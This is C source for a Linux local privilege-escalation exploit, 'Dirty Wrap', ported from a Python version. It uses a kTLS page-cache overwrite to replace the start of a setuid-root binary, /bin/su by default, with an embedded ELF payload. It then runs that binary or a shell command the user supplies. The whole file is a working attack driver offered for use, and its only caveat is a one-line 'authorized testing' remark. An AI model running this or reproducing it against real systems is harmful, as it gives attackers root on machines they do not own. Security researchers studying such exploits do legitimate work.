/*
 * SPDX-License-Identifier: MIT
 *
 * Dirty Wrap - C port of DirtyWrap.py.
 *
 * Page-cache overwrite primitive for the Linux kTLS send path. The target is
 * the leading part of any readable setuid-root file, replaced in page cache
 * with a complete freestanding ELF payload embedded at link time. This avoids
 * assumptions about the target's ELF layout or entry point.
 *
 * Usage: DirtyWrap [target] [command]
 *   target   default: /bin/su
 *   command  optional shell command to run after patching; when omitted the
 *            target itself is executed directly.
 *
 * For authorized testing only.
 */

#define _GNU_SOURCE

#include "utils.h"

#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>

#define DEFAULT_TARGET "/bin/su"

/* Symbols synthesized by `ld -r -b binary -o payload.o payload`. */
extern const unsigned char _binary_payload_start[];
extern const unsigned char _binary_payload_end[];
#define PAYLOAD (_binary_payload_start)
#define PAYLOAD_LEN ((size_t)(_binary_payload_end - _binary_payload_start))

static void die(const char *what)
{
    fprintf(stderr, "DirtyWrap: %s: %s\n", what, strerror(errno));
    exit(EXIT_FAILURE);
}

static void usage(FILE *stream, const char *prog)
{
    fprintf(stream,
            "usage: %s [target] [command]\n"
            "  target   readable setuid-root file to patch in page cache"
            " (default: " DEFAULT_TARGET ")\n"
            "  command  optional shell command to run after patching;"
            " if omitted, target is exec'd directly\n",
            prog);
}

int main(int argc, char **argv)
{
    const char *target_path = DEFAULT_TARGET;
    const char *command = NULL;
    const char *failed_step = NULL;
    int target;
    struct stat st;
    int init_result;
    int patch_result;

    if (argc > 1 && (!strcmp(argv[1], "-h") || !strcmp(argv[1], "--help"))) {
        usage(stdout, argv[0]);
        return 0;
    }
    if (argc > 3) {
        usage(stderr, argv[0]);
        return 2;
    }
    if (argc > 1)
        target_path = argv[1];
    if (argc > 2)
        command = argv[2];

    if (PAYLOAD_LEN == 0) {
        fprintf(stderr, "DirtyWrap: embedded payload is empty\n");
        return 1;
    }

    target = open(target_path, O_RDONLY | O_CLOEXEC);
    if (target < 0)
        die("open target");

    if (fstat(target, &st) < 0)
        die("fstat target");
    if (!S_ISREG(st.st_mode)) {
        fprintf(stderr, "DirtyWrap: %s is not a regular file\n", target_path);
        return 1;
    }
    if (st.st_size < (off_t)PAYLOAD_LEN) {
        fprintf(stderr,
                "DirtyWrap: %s is only %lld bytes, smaller than the %zu-byte "
                "payload; DirtyWrap cannot extend a file\n",
                target_path, (long long)st.st_size, PAYLOAD_LEN);
        return 1;
    }
    if (st.st_uid != 0 || !(st.st_mode & S_ISUID)) {
        fprintf(stderr,
                "[!] warning: %s is not setuid-root (uid=%u mode=%04o)\n",
                target_path, (unsigned)st.st_uid,
                (unsigned)(st.st_mode & 07777));
    }

    fprintf(stderr, "[+] target:  %s\n", target_path);
    fprintf(stderr, "[+] payload: %zu bytes\n", PAYLOAD_LEN);
    if (command)
        fprintf(stderr, "[+] command: sh -c '%s'\n", command);

    init_result = dirtywrap_init(&failed_step);
    if (init_result != DIRTYWRAP_INIT_OK)
        die(failed_step ? failed_step : "dirtywrap_init");

    patch_result = dirtywrap_patch_file(target, 0, PAYLOAD, PAYLOAD_LEN, 0);
    if (patch_result != DIRTYWRAP_PATCH_OK)
        die("patch file");

    if (command) {
        execl("/bin/sh", "sh", "-c", command, (char *)NULL);
        die("execl /bin/sh");
    }

    execl(target_path, target_path, (char *)NULL);
    die("execl target");
}
